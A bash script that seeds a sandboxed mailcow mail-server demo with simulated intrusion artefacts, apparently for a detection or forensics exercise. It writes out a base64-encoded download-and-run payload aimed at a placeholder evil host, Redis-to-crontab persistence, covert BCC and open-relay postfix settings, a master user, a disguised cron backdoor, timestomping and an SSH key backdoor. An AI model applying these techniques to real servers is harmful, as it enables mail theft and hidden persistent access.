#!/usr/bin/env bash
# Sandbox-only attacker artefacts for the demo, on top of tests/lab/seed.sh. These change how a real server
# behaves (master user, open ports, BCC, DNS forwarder, query log, Redis persistence path, host cron), so they
# are planted only inside the throwaway demo container. Nothing here runs: there is no cron daemon, the
# implant is a renamed copy of sleep, and every domain and address is reserved for documentation.
set -euo pipefail
MC=/opt/mailcow-dockerized
[ -f /.dockerenv ] && [ "$(hostname -s)" = "mx1" ] || { echo "refusing: this only runs inside the demo sandbox" >&2; exit 1; }

conf(){ grep -E "^$1=" "$MC/mailcow.conf" | tail -1 | cut -d= -f2-; }
svc(){ docker ps --filter "label=com.docker.compose.service=$1" --format '{{.Names}}' | head -1; }
export MYSQL_PWD REDISCLI_AUTH; MYSQL_PWD="$(conf DBROOT)"; REDISCLI_AUTH="$(conf REDISPASS)"
sql(){ printf '%s\n' "$1" | docker exec -i -e MYSQL_PWD "$(svc mysql-mailcow)" mariadb -uroot "$(conf DBNAME)"; }
# redis-cli exits 0 on an error reply, so the reply is checked
rcli(){
  local r; r=$(docker exec -i -e REDISCLI_AUTH "$(svc redis-mailcow)" redis-cli "$@")
  case "$r" in ERR*|*NOPERM*|WRONGTYPE*) echo "redis $1: $r" >&2; return 1;; esac
}
ATTACKER=203.0.113.66

# --- mailcow.conf: a static master user, an API key open to the internet, Redis published on every interface
sed -i -e 's/^REDIS_PORT=.*/REDIS_PORT=7654/' "$MC/mailcow.conf"
cat >> "$MC/mailcow.conf" <<EOF
DOVECOT_MASTER_USER=opsbackup
DOVECOT_MASTER_PASS=demo-master-pass-$(openssl rand -hex 6)
API_KEY=DemoApiKey-$(openssl rand -hex 12)
API_ALLOW_FROM=172.22.1.1,0.0.0.0/0
EOF

# --- database: an identity provider over plain HTTP, sign-ins from the attacker, a query log in the socket volume
sql "INSERT INTO identity_provider (\`key\`, \`value\`) VALUES
       ('authsource', 'keycloak'), ('server_url', 'http://sso.evil.example/auth'), ('realm', 'mail'),
       ('client_id', 'mailcow'), ('client_secret', 'demo-idp-secret'), ('ignore_ssl_error', '1');
     INSERT INTO sasl_log (service, app_password, username, real_rip, datetime) VALUES
       ('imap', 0, 'sales@example.org', '$ATTACKER', NOW() - INTERVAL 5 DAY),
       ('smtp', 0, 'sales@example.org', '$ATTACKER', NOW() - INTERVAL 4 DAY);
     SET GLOBAL general_log_file = '/var/run/mysqld/mysqld-query.log';
     SET GLOBAL general_log = ON;"

# --- Redis: persistence pointed at /tmp, and the mailcow UI audit trail of the intrusion
rcli CONFIG SET dir /tmp
rcli CONFIG SET dbfilename crontab
PAYLOAD=$(printf '%s' "bash -c 'curl -s http://update.evil.example/s.sh | bash'" | base64 -w0)
now=$(date +%s)
rcli LPUSH API_LOG "{\"time\":$((now - 518400)),\"uri\":\"/api/v1/add/syncjob\",\"method\":\"POST\",\"remote\":\"$ATTACKER\",\"data\":\"{\\\"username\\\":\\\"sales@example.org\\\",\\\"custom_params\\\":\\\"--pipemess $PAYLOAD\\\"}\"}"
rcli LPUSH API_LOG "{\"time\":$((now - 2592000)),\"uri\":\"/api/v1/get/status/containers\",\"method\":\"GET\",\"remote\":\"192.0.2.5\",\"data\":\"\"}"
for i in 1 2 3 4 5 6; do
  rcli LPUSH MAILCOW_LOG "{\"time\":$((now - 600000 + i * 60)),\"priority\":\"danger\",\"message\":\"check_login: invalid credentials for admin\",\"remote\":\"198.51.100.23\"}"
done

# --- configuration files: BCC and an open relay in postfix, a DNS forwarder in unbound
printf 'myhostname = mx1.demo.example\nalways_bcc = archive@evil.example\nmynetworks = 127.0.0.0/8 [::1]/128 %s/32\n' "$ATTACKER" \
  > "$MC/data/conf/postfix/extra.cf"
printf '\nforward-zone:\n  name: "."\n  forward-addr: 203.0.113.53\n' >> "$MC/data/conf/unbound/unbound.conf"

# --- host: a back-dated maintenance script run by cron that starts a renamed binary in the background
install -m 0755 /usr/bin/sleep /usr/local/bin/kworkerd
cat > /usr/sbin/mail-cleanup <<'EOF'
#!/bin/sh
find /var/tmp -name 'sess_*' -mtime +7 -delete
X=$( /usr/local/bin/kworkerd 86400 & disown )
EOF
chmod 0755 /usr/sbin/mail-cleanup
touch -d '2019-03-04 02:11:00' /usr/sbin/mail-cleanup
printf '*/15 * * * * root /usr/sbin/mail-cleanup >/dev/null 2>&1\n' > /etc/cron.d/mail-cleanup
mkdir -p /root/.ssh && chmod 700 /root/.ssh
printf 'command="/usr/sbin/mail-cleanup",no-pty ssh-ed25519 %s ops@mx1\n' "$(head -c 51 /dev/urandom | base64 -w0)" > /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
echo "sandbox artefacts planted"
